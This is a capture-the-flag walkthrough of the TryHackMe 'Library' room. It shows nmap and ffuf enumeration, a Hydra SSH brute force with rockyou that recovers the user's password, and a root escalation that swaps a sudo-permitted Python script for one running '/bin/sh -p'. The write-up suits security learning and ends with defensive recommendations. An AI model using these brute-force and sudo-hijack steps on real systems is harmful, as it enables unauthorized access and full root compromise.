# Library :TryHackMe walkthrough

> A beginner Linux challenge involving network reconnaissance, web enumeration, credential discovery, SSH access, and privilege escalation.

| Category | Details |
| --- | --- |
| Difficulty | Easy |
| Target | Library |
| Skills | Enumeration, Web, Linux, Privilege Escalation |
| Tools | Nmap, FFUF, SSH |
| Operating System | Linux |

## Reconnaissance

I started by scanning the target to identify open ports and determine which services were running.

```bash
nmap -sC -sV   <Target-ip>
```

The scan identified two open ports.

```text
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.8 (Ubuntu Linux; protocol 2.0)
|_vmware-version: ERROR: Script execution failed (use -d to debug)
|_rpcinfo: ERROR: Script execution failed (use -d to debug)
| ssh-hostkey: 
|   2048 c4:2f:c3:47:67:06:32:04:ef:92:91:8e:05:87:d5:dc (RSA)
|   256 68:92:13:ec:94:79:dc:bb:77:02:da:99:bf:b6:9d:b0 (ECDSA)
|_  256 43:e8:24:fc:d8:b8:d3:aa:c2:48:08:97:51:dc:5b:7d (ED25519)
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_vmware-version: ERROR: Script execution failed (use -d to debug)
|_hnap-info: ERROR: Script execution failed (use -d to debug)
|_http-title: Welcome to  Blog - Library Machine
| http-robots.txt: 1 disallowed entry 
|_/
|_http-trane-info: ERROR: Script execution failed (use -d to debug)
|_http-server-header: ERROR: Script execution failed (use -d to debug)
|_https-redirect: ERROR: Script execution failed (use -d to debug)
|_rpcinfo: ERROR: Script execution failed (use -d to debug)
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
```

SSH was available for remote access, while the HTTP service indicated that a web server was running on the target.

I decided to investigate the website first because web services can expose information that may help identify an entry point.

## Enumeration

### Web Enumeration

I opened the target IP address in my browser and found a basic website.

so before doing anything else i tried to see what the website is about to see if i can find anything that can help me . and there is not much things i can find i tried to translate the blogs but nothing help full , i also tried to use the comment section to exploit it but nothing there too.

![Library target website blog homepage](../images/library/347a1aa0-2265-4a04-8156-6474bb33f78f.png)

The website did not reveal much information through its main page, so I decided to search for additional directories and files.

I used FFUF to discover hidden paths.

```shell
ffuf -u http://<target-ip/FUZZ -w /usr/share/wordlists/dirb/common.txt
```

```bash
        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://10.82.148.181/FUZZ
 :: Wordlist         : FUZZ: /usr/share/wordlists/dirb/common.txt
 :: Threads          : 40
 :: Matcher          : Response status: 200,204,301,302,307,401,403,405,500
 :: Filter           : Response status: 404
________________________________________________

/.htaccess              [Status: 403, Size: 297, Words: 8, Lines: 10]
/.hta                   [Status: 403, Size: 292, Words: 8, Lines: 10]
/.htpasswd              [Status: 403, Size: 297, Words: 8, Lines: 10]
/images/                [Status: 301, Size: 315, Words: 7, Lines: 10]
/index.html             [Status: 200, Size: 5439, Words: 801, Lines: 112]
/robots.txt             [Status: 200, Size: 33, Words: 3, Lines: 2]
/server-status          [Status: 403, Size: 301, Words: 8, Lines: 10]

________________________________________________
:: Finished in 0.62s
```

The scan identified several paths.

```text
/images
/robots.txt
```

`/images/` → Directory discovered, potentially exposing uploaded images and other files stored on the web server. so we will move on to `/robots.txt/`

![robots.txt contents revealing rockyou hint](../images/library/e6933b0e-c197-44da-9bb5-41733e9cf827.png)

### SSH Brute-Force Preparation

After inspecting `robots.txt`, I discovered a clue: `rockyou`. This suggests that the **RockYou wordlist** may be useful for password brute-forcing. During the initial reconnaissance, I also discovered that SSH (port 22) was open, giving us another possible attack vector.

However, to perform a brute-force attack, we first need a valid username. Since I couldn't find any usernames during the initial enumeration, I went back and inspected the website's blog posts and comments. While reading through them, I found the author's name: **meliodas**. This gave me a strong candidate for the SSH username.

With a potential username and password wordlist identified, I decided to use **Hydra**, a fast online brute-force tool, to test passwords from `rockyou.txt` against the `meliodas` SSH account.

This provided a possible route to initial access.

```shell
hydra -l meliodas -P /usr/share/wordlists/rockyou.txt ssh://<target-ip> -t 4
```

```shell
Hydra v9.3 (c) 2022 by van Hauser/THC & David Maciejak

Hydra (https://github.com/vanhauser-thc/thc-hydra)
starting at 2026-11-06 18:00:55

[DATA] max 4 tasks per 1 server, overall 4 tasks
[DATA] attacking ssh://10.82.148.181:22/
[STATUS] 44.00 tries/min, 44 tries in 00:01h, 14344355 to do
[STATUS] 34.33 tries/min, 103 tries in 00:03h, 14344296 to do
[STATUS] 29.14 tries/min, 204 tries in 00:07h, 14344195 to do

[22][ssh] host: 10.82.148.181
login: meliodas
password: iloveyou1

1 of 1 target successfully completed, 1 valid password found.

Hydra finished at 2026-11-06 18:09:09
```

### SSH Enumeration

Since SSH was open, I attempted to use the discovered credentials to authenticate.

```bash
ssh meliodas@<target-ip>
```

The authentication was successful using the password `iloveyou1`, and I obtained access to the system as the user `meliodas`.

This confirmed that the credentials discovered during web enumeration were valid for SSH authentication.

## Exploitation

### Initial Access

After logging in, I checked the current user and hostname to understand my environment.

```bash
whoami

id
```

Output:

```text
meliodas

gid=1000(meliodas) groups=1000(meliodas),4(adm),24(cdrom),30(dip),46(plugdev),114(lpadmin),115(sambashare)
```

I then checked the contents of the user's home directory.

```bash
meliodas@ubuntu:~$ ls

bak.py  user.txt
```

I found a file containing the user flag.

After reading it, I had completed the user-level objective.

**User Flag:**

`flag{hidden}`

## Privilege Escalation

### Checking User Privileges

After obtaining user access, I checked whether the account could execute any commands with elevated privileges.

```bash
meliodas@ubuntu:~$ sudo -l
Matching Defaults entries for meliodas on ubuntu:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User meliodas may run the following commands on ubuntu:
    (ALL) NOPASSWD: /usr/bin/python* /home/meliodas/bak.py
```

The output showed that the user could execute Python as root without providing a password.I ran `sudo -l` to check which commands the user could execute with elevated privileges. The output revealed that `meliodas` could run `/home/meliodas/`[`bak.py`](http://bak.py) using Python as any user, including root, without requiring a password (`NOPASSWD`). This was an interesting privilege escalation opportunity, so I decided to inspect the Python script and check whether it could be exploited to gain root access.

This was significant because unrestricted execution of an interpreter with root privileges could allow the user to execute commands as root.

first lets see what is in that file :

```shell
$ cat bak.py
#!/usr/bin/env python
import os
import zipfile

def zipdir(path, ziph):
    for root, dirs, files in os.walk(path):
        for file in files:
            ziph.write(os.path.join(root, file))

if __name__ == '__main__':
    zipf = zipfile.ZipFile('/var/backups/website.zip', 'w', zipfile.ZIP_DEFLATED)
    zipdir('/var/www/html', zipf)
    zipf.close()
```

```shell
$ ls -ld /var/backups
drwxr-xr-x 2 root root 4096 Aug 24  2019 /var/backups
$ ls -la /usr/bin/python* /home/meliodas/bak.py
-rw-r--r-- 1 root root     353 Aug 23  2019 /home/meliodas/bak.py
lrwxrwxrwx 1 root root       9 Nov 23  2017 /usr/bin/python -> python2.7
lrwxrwxrwx 1 root root       9 Nov 23  2017 /usr/bin/python2 -> python2.7
-rwxr-xr-x 1 root root 3492656 Nov 12  2018 /usr/bin/python2.7
lrwxrwxrwx 1 root root       9 Aug 23  2019 /usr/bin/python3 -> python3.5
-rwxr-xr-x 2 root root 4464368 Nov 12  2018 /usr/bin/python3.5
-rwxr-xr-x 2 root root 4464368 Nov 12  2018 /usr/bin/python3.5m
lrwxrwxrwx 1 root root      10 Aug 23  2019 /usr/bin/python3m -> python3.5m
$ cp bak.py bak.py.backup
$ rm bak.py
rm: remove write-protected regular file 'bak.py'? yes
```

### Obtaining Root Access

After inspecting [`bak.py`](http://bak.py), I found that it was owned by root and could not be modified directly by `meliodas`. I also discovered that the backup directory `/var/backups` was not writable by my user.

Since the script itself was protected, I explored another approach. I first created backup copies of the original script and then attempted to replace it with a Python script that executes `/bin/sh` with elevated privileges.

The important part of the replacement script was:

```shell
$ cp bak.py bak.py.backup
$ rm bak.py
rm: remove write-protected regular file 'bak.py'? yes
$ ls
bak.py.backup  script.py  shell.py  user.txt
$ cat > /home/meliodas/bak.py <<'PY'
import os
os.execl("/bin/sh", "sh", "-p")
PY> > > 
$ sudo /usr/bin/python /home/meliodas/bak.py
```

Since the original [`bak.py`](http://bak.py) was owned by root and could not be modified directly, I first created a backup of the original file using `cp` [`bak.py`](http://bak.py) [`bak.py`](http://bak.py)`.backup`. I then removed the original script and created a new [`bak.py`](http://bak.py) containing a small Python payload.

```shell
cp bak.py bak.py.backup
rm bak.py
```

Next, I created the replacement script:

```shell
cat > /home/meliodas/bak.py <<'PY'
import os
os.execl("/bin/sh", "sh", "-p")
PY> > > 
```

Here is what the code does:

- import os imports Python's OS module.
- os.execl() replaces the running Python process with another program.
- /bin/sh launches a shell.
- \-p tells the shell to preserve its elevated privileges. Finally, I executed the replacement script using the sudo permission discovered earlier:

Finally, I executed the replacement script using the sudo permission discovered earlier:

```shell
sudo /usr/bin/python /home/meliodas/bak.py
```

Because the sudo rule allows this specific script to run as root without a password, the intended result is a shell running with root privileges.

**The key vulnerability:** The sudo rule trusted a script path that could be replaced, allowing the permitted root-level Python execution to potentially become a privilege escalation path.

**Root Flag:**

```shell
# find / -iname *"root.txt*" 2>/dev/null
/root/root.txt
^C
# cat /root/root.txt
```

`flag{hidden}`

## Conclusion

Through this room, I practiced the complete process of identifying and exploiting security weaknesses, starting with web reconnaissance and directory enumeration, followed by discovering clues in `robots.txt`, identifying a potential username, and using Hydra to gain SSH access. After obtaining access as `meliodas`, I investigated the user's sudo permissions and discovered a vulnerable Python backup script that provided a potential path to privilege escalation. This room helped me understand how misconfigured sudo permissions and poorly secured scripts can expose a system to privilege escalation.

## Lessons Learned & Security Recommendations

- **Secure Sensitive Files:** Restrict access to backup scripts and ensure they cannot be modified or replaced by unprivileged users.
- **Proper Sudo Configuration:** Avoid granting broad or unsafe sudo permissions to interpreters such as Python. Allow only strictly necessary commands.
- **Protect SSH Access:** Use strong passwords or SSH key authentication, disable password-based login where possible, and implement rate limiting to prevent brute-force attacks.
- **Hide Sensitive Information:** Avoid exposing useful internal information, usernames, or unnecessary paths through `robots.txt`, blog posts, or website content.
- **Monitor Authentication Attempts:** Keep track of repeated failed SSH login attempts and investigate suspicious activity.
- **Apply Least Privilege:** Users and services should only have the permissions required to perform their intended tasks.

The main takeaway is that a combination of weak credentials, exposed information, and misconfigured permissions can compromise an entire system. Proper access control and regular security audits can help prevent these attacks.
